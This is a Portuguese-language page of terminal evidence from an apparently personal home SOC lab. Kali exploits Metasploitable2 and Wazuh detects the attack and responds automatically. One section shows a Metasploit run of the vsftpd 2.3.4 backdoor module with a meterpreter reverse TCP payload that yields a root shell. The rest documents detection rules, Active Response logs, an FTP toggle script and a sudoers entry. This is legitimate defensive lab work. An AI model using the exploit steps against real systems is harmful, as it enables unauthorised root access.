# 📋 Evidências de Terminal — Home SOC Lab #2 (Metasploitable2 + Wazuh)

Este documento reúne os blocos de comando e saída **reais e validados** durante a execução do projeto, organizados por máquina. Serve como complemento ao [README principal](https://github.com/OlivattoDev/cybersecurity-portfolio/blob/main/lab-metasploitable2/README.md).

> Apenas blocos que **funcionaram** (ou que documentam um erro relevante já explicado no README) estão aqui. Saída repetitiva de debug (ex: carregamento de centenas de decoders/regras do Wazuh) foi omitida por brevidade.
> 

---

## 🖥️ Kali Linux (atacante — 192.168.56.20)

### Conectividade com o alvo

```
┌──(kali㉿kali)-[~]
└─$ ping -c 4 192.168.56.40
PING 192.168.56.40 (192.168.56.40) 56(84) bytes of data.
64 bytes from 192.168.56.40: icmp_seq=1 ttl=64 time=2.02 ms
64 bytes from 192.168.56.40: icmp_seq=2 ttl=64 time=2.72 ms
64 bytes from 192.168.56.40: icmp_seq=3 ttl=64 time=2.04 ms
64 bytes from 192.168.56.40: icmp_seq=4 ttl=64 time=2.93 ms

--- 192.168.56.40 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3127ms
rtt min/avg/max/mdev = 2.021/2.428/2.931/0.403 ms
```

### Acesso SSH ao alvo (compatibilidade legada)

```
┌──(kali㉿kali)-[~]
└─$ ssh -oHostKeyAlgorithms=+ssh-rsa -oPubkeyAcceptedKeyTypes=+ssh-rsa msfadmin@192.168.56.40
The authenticity of host '192.168.56.40 (192.168.56.40)' can't be established.
RSA key fingerprint is: SHA256:BQHm5EoHX9GCiOLuVscegPXLQOsuPs+E9d/rrJB84rk
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.56.40' (RSA) to the list of known hosts.
msfadmin@192.168.56.40's password:
Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686
```

### Exploração do backdoor vsftpd 2.3.4 (CVE-2011-2523)

```
┌──(kali㉿kali)-[~]
└─$ msfconsole -q
msf > use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.40
RHOSTS => 192.168.56.40
msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.20
LHOST => 192.168.56.20
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] Started reverse TCP handler on 192.168.56.20:4444
[*] 192.168.56.40:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 192.168.56.40:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 192.168.56.40:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 192.168.56.40:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (192.168.56.20:4444 -> 192.168.56.40:49191) at 2026-12-29 19:54:09 -0300

meterpreter > getuid
Server username: root
```

### Validação do ciclo de Active Response (porta fechando e reabrindo sozinha)

```
┌──(kali㉿kali)-[~]
└─$ nmap -p 21 192.168.56.40
Starting Nmap 7.99 ( https://nmap.org )
PORT   STATE  SERVICE
21/tcp closed ftp
```

*(logo após o exploit — Active Response desabilitou o serviço automaticamente)*

```
┌──(kali㉿kali)-[~]
└─$ nmap -p 21 192.168.56.40
Starting Nmap 7.99 ( https://nmap.org )
PORT   STATE SERVICE
21/tcp open  ftp
```

*(~2 minutos depois, sem nenhuma intervenção manual — reversão automática via timeout)*

---

## 🛡️ Wazuh Manager (192.168.56.10)

### Validação de sintaxe das regras customizadas

```
ubuntu@wazuh-manager:~$ sudo /var/ossec/bin/wazuh-analysisd -t
...
2026/12/27 wazuh-analysisd rules-config.c:371 at Read_Rules(): DEBUG: Adding rule: etc/rules/local_rules.xml
```

*(sem `CRITICAL`/`ERROR` — confirma que as regras 100101/100102 com `<match>` literal compilam corretamente, ao contrário das duas tentativas anteriores com decoders customizados usando `\d` e alternância `(A|B)`, que falhavam com `Syntax error on regex`)*

### Regras disparando corretamente (alerts.json)

```json
{"timestamp":"2026-12-29T18:52:34.590-0300","rule":{"level":10,"description":"Multiplas conexoes FTP ultra-rapidas em sequencia - padrao compativel com exploracao automatizada do backdoor vsftpd 2.3.4 (CVE-2011-2523)","id":"100102","mitre":{"id":["T1190"],"tactic":["Initial Access"],"technique":["Exploit Public-Facing Application"]},"frequency":2,"firedtimes":1,"groups":["local","syslog","sshd","exploit","brute_force"]},"agent":{"id":"000","name":"wazuh-manager"},"full_log":"xinetd[19756]: EXIT: ftp duration=0(sec)","location":"192.168.56.40"}
```

### Active Response completo — disparo, registro no timeout e reversão automática

```
2026/12/29 19:54:08 wazuh-analysisd[102879]: DEBUG: Send AR to execd: toggle-ftp-metasploitable120
2026/12/29 19:54:08 wazuh-execd[102865]: DEBUG: Received message: '...rule":{"id":"100102"...'
2026/12/29 19:54:08 wazuh-execd[102865]: DEBUG: Executing command 'active-response/bin/toggle-ftp-metasploitable.sh ... "command":"add" ...'
2026/12/29 19:54:09 wazuh-execd[102865]: DEBUG: Adding command '...' to the timeout list, with a timeout of '120s'.
2026/12/29 19:56:09 wazuh-execd[102865]: DEBUG: Executing command '...' after a timeout of '120s'
```

*(este é o log que comprova o ciclo completo: detecção às 19:54:08, resposta imediata, registro correto no timeout — algo que só passou a funcionar após adicionar o `echo $INPUT_JSON` no script — e reversão automática exatos 120 segundos depois, às 19:56:09, sem nenhuma ação manual)*

### Log da própria Active Response (active-responses.log)

```
 * Stopping internet superserver xinetd
   ...done.
 * Starting internet superserver xinetd
   ...done.
Tue Dec 29 19:54:09 PM -03 2026 toggle-ftp-metasploitable.sh: FTP desabilitado na Metasploitable2 (resposta a exploracao detectada)
```

### Teste manual do script de Active Response (validação isolada)

```
ubuntu@wazuh-manager:~$ echo '{"version":1,"command":"add","parameters":{}}' | sudo /var/ossec/active-response/bin/toggle-ftp-metasploitable.sh
{"version":1,"command":"add","parameters":{}}

ubuntu@wazuh-manager:~$ echo '{"version":1,"command":"delete","parameters":{}}' | sudo /var/ossec/active-response/bin/toggle-ftp-metasploitable.sh
{"version":1,"command":"delete","parameters":{}}
```

### Acesso SSH sem senha validado (Manager → Metasploitable2)

```
ubuntu@wazuh-manager:~$ sudo ssh metasploitable2 "whoami"
msfadmin
```

---

## 🐧 Metasploitable2 (alvo — 192.168.56.40)

### Configuração de IP estático

```
root@metasploitable:/home/msfadmin# /etc/init.d/networking restart
 * Reconfiguring network interfaces...                                 [ OK ]
root@metasploitable:/home/msfadmin# ifconfig eth0
eth0      Link encap:Ethernet  HWaddr 08:00:27:9a:7e:09
          inet addr:192.168.56.40  Bcast:192.168.56.255  Mask:255.255.255.0
          inet6 addr: fe80::a00:27ff:fe9a:7e09/64 Scope:Link
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1

root@metasploitable:/home/msfadmin# ping -c 4 192.168.56.40
PING 192.168.56.40 (192.168.56.40) 56(84) bytes of data.
64 bytes from 192.168.56.40: icmp_seq=1 ttl=64 time=0.017 ms
64 bytes from 192.168.56.40: icmp_seq=2 ttl=64 time=0.079 ms
64 bytes from 192.168.56.40: icmp_seq=3 ttl=64 time=0.017 ms
64 bytes from 192.168.56.40: icmp_seq=4 ttl=64 time=0.012 ms

--- 192.168.56.40 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 2998ms
```

### Diagnóstico da limitação do agente Wazuh (glibc incompatível)

```
root@metasploitable:~# /var/ossec/bin/manage_agents
/var/ossec/bin/manage_agents: /lib/tls/i686/cmov/libc.so.6: version `GLIBC_2.10' not found (required by /var/ossec/bin/../lib/libwazuhext.so)

root@metasploitable:~# /var/ossec/bin/wazuh-control start
/var/ossec/bin/wazuh-execd: /lib/tls/i686/cmov/libc.so.6: version `GLIBC_2.10' not found (required by /var/ossec/bin/../lib/libwazuhext.so)
wazuh-execd: Configuration error. Exiting
```

*(confirma que nem o binário principal nem o daemon de Active Response conseguem rodar nesse sistema legado — fundamentou a decisão de implementar a Active Response do lado do Manager)*

### Descoberta de que o vsftpd roda via xinetd

```
root@metasploitable:~# /etc/init.d/vsftpd restart
-bash: /etc/init.d/vsftpd: No such file or directory

root@metasploitable:~# ps aux | grep vsftpd
(nenhum processo persistente)

root@metasploitable:~# ls /etc/xinetd.d/ | grep -i ftp
vsftpd
```

### Configuração de log do xinetd (achado técnico-chave da detecção)

```
root@metasploitable:~# cat /etc/xinetd.d/vsftpd
service ftp
{
        socket_type             = stream
        wait                    = no
        server                  = /usr/sbin/vsftpd
        log_on_success          += DURATION USERID
        log_on_failure          += USERID
        disable                 = no
}
```

```
root@metasploitable:~# tail -n 10 /var/log/syslog
Dec 29 18:11:44 metasploitable xinetd[19679]: START: ftp pid=19680 from=192.168.56.20
Dec 29 18:11:44 metasploitable xinetd[19679]: EXIT: ftp duration=0(sec)
```

*(este par de linhas — conexão aberta e fechada em `duration=0` — é o padrão exato que as regras 100101/100102 detectam)*

### Script wrapper de Active Response testado manualmente

```
root@metasploitable:~# cat /usr/local/bin/toggle-ftp.sh
#!/bin/bash
if [ "$1" == "disable" ]; then
    sed -i 's/disable[[:space:]]*=[[:space:]]*no/disable = yes/' /etc/xinetd.d/vsftpd
elif [ "$1" == "enable" ]; then
    sed -i 's/disable[[:space:]]*=[[:space:]]*yes/disable = no/' /etc/xinetd.d/vsftpd
fi
/etc/init.d/xinetd restart
```

### Sudoers liberado para o script (sem senha, restrito a um único comando)

```
msfadmin ALL=(root) NOPASSWD: /usr/local/bin/toggle-ftp.sh
```

---
